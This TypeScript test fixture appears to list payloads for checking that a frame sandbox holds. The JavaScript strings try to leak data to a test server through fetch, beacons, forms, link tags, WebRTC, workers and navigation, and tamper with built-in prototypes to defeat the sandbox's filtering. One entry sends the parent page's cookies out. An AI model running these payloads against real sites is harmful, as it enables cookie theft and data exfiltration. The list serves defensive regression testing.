/**
 * Pages that try to get something out of a visual's frame, or something into it. `C` is the origin of a
 * server that must hear nothing, `U` the port of a UDP socket that must not either. Each has to stay here
 * once it is known: a change of lib/visuals/bootstrap.ts or frame.ts is judged by this list.
 */
export const visualAttacks = (C: string, U: number): Record<string, string> => ({
  fetch: `fetch("${C}/fetch",{mode:"no-cors"})`,
  xhr: `var x=new XMLHttpRequest();x.open("GET","${C}/xhr");x.send()`,
  beacon: `navigator.sendBeacon("${C}/beacon","a")`,
  img: `new Image().src="${C}/img"`,
  nav: `location.href="${C}/nav"`,
  meta: `document.head.insertAdjacentHTML("beforeend",'<meta http-equiv="refresh" content="0;url=${C}/meta">')`,
  top: `top.location="${C}/top"`,
  open: `window.open("${C}/open")`,
  form: `document.body.insertAdjacentHTML("beforeend",'<form id=f action="${C}/form"><input name=a value=b></form>');f.submit()`,
  css: `document.body.insertAdjacentHTML("beforeend",'<style>@import "${C}/cssi";body{background:url(${C}/css)}</style>')`,
  linkCreate: `var l=document.createElement("link");l.rel="preconnect";l.href="${C}";document.head.append(l)`,
  linkHtml: `document.body.innerHTML='<link rel="preconnect" href="${C}"><link rel="stylesheet" href="${C}/link"><link rel="prefetch" href="${C}/pre">'`,
  linkNS: `var l=document.createElementNS("http://www.w3.org/1999/xhtml","link");l.rel="preconnect";l.href="${C}";document.head.append(l)`,
  linkCase: `var l=document.createElement("LINK");l.rel="preconnect";l.href="${C}";document.head.append(l)`,
  linkTpl: `var t=document.createElement("template");t.innerHTML='<div><template><link rel=preconnect href="${C}"></template></div>';document.body.append(t.content.cloneNode(true));document.body.append(document.querySelector("template").content)`,
  linkCE: `class X extends HTMLLinkElement{};customElements.define("x-l",X,{extends:"link"});var l=new X();l.rel="preconnect";l.href="${C}";document.head.append(l)`,
  linkDoc: `var d=document.implementation.createDocument("http://www.w3.org/1999/xhtml","link");d.documentElement.rel="preconnect";d.documentElement.href="${C}";document.head.append(document.adoptNode(d.documentElement))`,
  linkParser: `var d=new DOMParser().parseFromString('<link rel=preconnect href="${C}">',"text/html");document.head.append(document.adoptNode(d.querySelector("link")))`,
  linkRange: `document.body.append(document.createRange().createContextualFragment('<link rel=preconnect href="${C}">'))`,
  linkUnsafe: `document.body.setHTMLUnsafe('<link rel=preconnect href="${C}">')`,
  linkSvg: `var s=document.createElementNS("http://www.w3.org/2000/svg","svg");document.body.append(s);s.innerHTML='<foreignObject><link xmlns="http://www.w3.org/1999/xhtml" rel="preconnect" href="${C}"/></foreignObject>'`,
  linkXslt: `var p=new XSLTProcessor()`,
  linkWrite: `document.write('<link rel=preconnect href="${C}">')`,
  linkExec: `document.designMode="on";document.execCommand("selectAll");document.execCommand("insertHTML",false,'<link rel=preconnect href="${C}">')`,
  linkOuter: `var d=document.createElement("p");document.body.append(d);d.outerHTML='<link rel=preconnect href="${C}">'`,
  linkShadow: `var d=document.createElement("div");document.body.append(d);d.attachShadow({mode:"open"}).innerHTML='<link rel=preconnect href="${C}">'`,
  iframe: `var f=document.createElement("iframe");document.body.append(f);new f.contentWindow.RTCPeerConnection`,
  iframeSrcdoc: `document.body.insertAdjacentHTML("beforeend",'<iframe srcdoc="&lt;script&gt;fetch(&quot;${C}/nested&quot;,{mode:&quot;no-cors&quot;});new RTCPeerConnection({iceServers:[{urls:&quot;stun:127.0.0.1:${U}&quot;}]}).createDataChannel(1)&lt;/script&gt;"></iframe>')`,
  rtc: `var p=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${U}"}]});p.createDataChannel("a");p.createOffer().then(o=>p.setLocalDescription(o))`,
  rtcProto: `var W=Object.getPrototypeOf(window);var p=new (W.RTCPeerConnection||Window.prototype.RTCPeerConnection)({iceServers:[{urls:"stun:127.0.0.1:${U}"}]});p.createDataChannel("a");p.createOffer().then(o=>p.setLocalDescription(o))`,
  ws: `new WebSocket("ws://127.0.0.1:${new URL(C).port}/ws")`,
  es: `new EventSource("${C}/es")`,
  worker: `new Worker(URL.createObjectURL(new Blob(['fetch("${C}/worker",{mode:"no-cors"})'])))`,
  blobNav: `location=URL.createObjectURL(new Blob(['<script>fetch("${C}/blob",{mode:"no-cors"})</scr'+'ipt>'],{type:"text/html"}))`,
  dataNav: `location='data:text/html,<img src="${C}/data">'`,
  spec: `var s=document.createElement("script");s.type="speculationrules";s.textContent=JSON.stringify({prefetch:[{source:"list",urls:["${C}/spec"]}]});document.head.append(s)`,
  importJs: `import("${C}/import")`,
  video: `var v=document.createElement("video");v.src="${C}/video";document.body.append(v);v.load()`,
  svgImg: `document.body.insertAdjacentHTML("beforeend",'<svg><image href="${C}/svgi"/><use href="${C}/use#a"/></svg>')`,
  font: `new FontFace("a","url(${C}/font)").load()`,
  ping: `document.body.insertAdjacentHTML("beforeend",'<a id=q href="${C}/ping" ping="${C}/ping2">x</a>');q.click()`,
  base: `document.head.insertAdjacentHTML("beforeend",'<base href="${C}/">');new Image().src="b"`,
  storage: `localStorage.x=1;send("${C}")`,
  parentRead: `fetch("${C}/p?"+parent.document.cookie)`,
  js: `location="javascript:fetch('${C}/js',{mode:'no-cors'})"`,
  histNav: `navigation.navigate("${C}/navapi")`,
  imgHtml: `document.body.innerHTML='<img src="${C}/imghtml" srcset="${C}/ss 1x">'`,
});

const MARKUP = `'<p>x</p><link rel="dns-prefetch" href="//a.invalid"><iframe></iframe>'`;
/**
 * Pages that change the browser's own functions first, so that the frame's script would misjudge what it
 * lets in. None may end up with an element that loads or nests.
 */
export const visualTampering: Record<string, string> = {
  toStringTwice: `let n=0;document.body.append(document.createElement({toString(){return n++?"link":"p"}}))`,
  toStringTwiceNS: `let n=0;document.body.append(document.createElementNS("http://www.w3.org/1999/xhtml",{toString(){return n++?"iframe":"p"}}))`,
  push: `Array.prototype.push=()=>0;document.body.innerHTML=${MARKUP}`,
  iterator: `Array.prototype[Symbol.iterator]=function*(){};document.body.innerHTML=${MARKUP}`,
  call: `const c=Function.prototype.call;Function.prototype.call=function(t,...a){return this.name==="remove"?undefined:Reflect.apply(this,t,a)};document.body.innerHTML=${MARKUP}`,
  string: `window.String=()=>"p";document.body.append(document.createElement("link"))`,
  hasInstance: `Object.defineProperty(HTMLTemplateElement,Symbol.hasInstance,{value:()=>false});const d=document.createElement("div");document.body.append(d);d.innerHTML='<template><link rel="dns-prefetch" href="//a.invalid"></template>';document.body.append(d.firstChild.content)`,
  templateGlobal: `window.HTMLTemplateElement=class{};const d=document.createElement("div");document.body.append(d);d.innerHTML='<template><link></template>';document.body.append(d.firstChild.content)`,
  arraySetter: `Object.defineProperty(Array.prototype,"0",{set(){},get(){},configurable:true});document.body.innerHTML=${MARKUP}`,
  meta: `const m=document.querySelector("meta");if(m){m.httpEquiv="x-dns-prefetch-control";m.content="on";document.head.append(m)}`,
  metaClone: `const m=document.querySelector("meta").cloneNode();m.httpEquiv="refresh";document.head.append(m)`,
  setHas: `Set.prototype.has=()=>false;document.body.innerHTML=${MARKUP}`,
  localName: `Object.defineProperty(Element.prototype,"localName",{get:()=>"p"});document.body.innerHTML=${MARKUP}`,
  walker: `TreeWalker.prototype.nextNode=()=>null;document.body.innerHTML=${MARKUP}`,
  fragment: `document.createDocumentFragment=()=>document.body;const s=document.createElementNS("http://www.w3.org/2000/svg","svg");document.body.append(s);s.innerHTML='<foreignObject><iframe></iframe></foreignObject>'`,
  ownerDoc: `Object.defineProperty(Node.prototype,"ownerDocument",{get(){return {}}});document.body.innerHTML=${MARKUP}`,
  htmlApis: `for(const o of [Element.prototype,ShadowRoot.prototype,Range.prototype,Document])for(const k of Object.getOwnPropertyNames(o))if(/html|fragment/i.test(k)&&!/^(get|innerHTML|outerHTML)/.test(k))try{const r=o===Document?Document[k](${MARKUP}):o===Range.prototype?document.createRange()[k](${MARKUP}):document.body[k](${MARKUP},${MARKUP});if(r&&r.nodeType)document.body.append(r.body||r)}catch{}`,
};
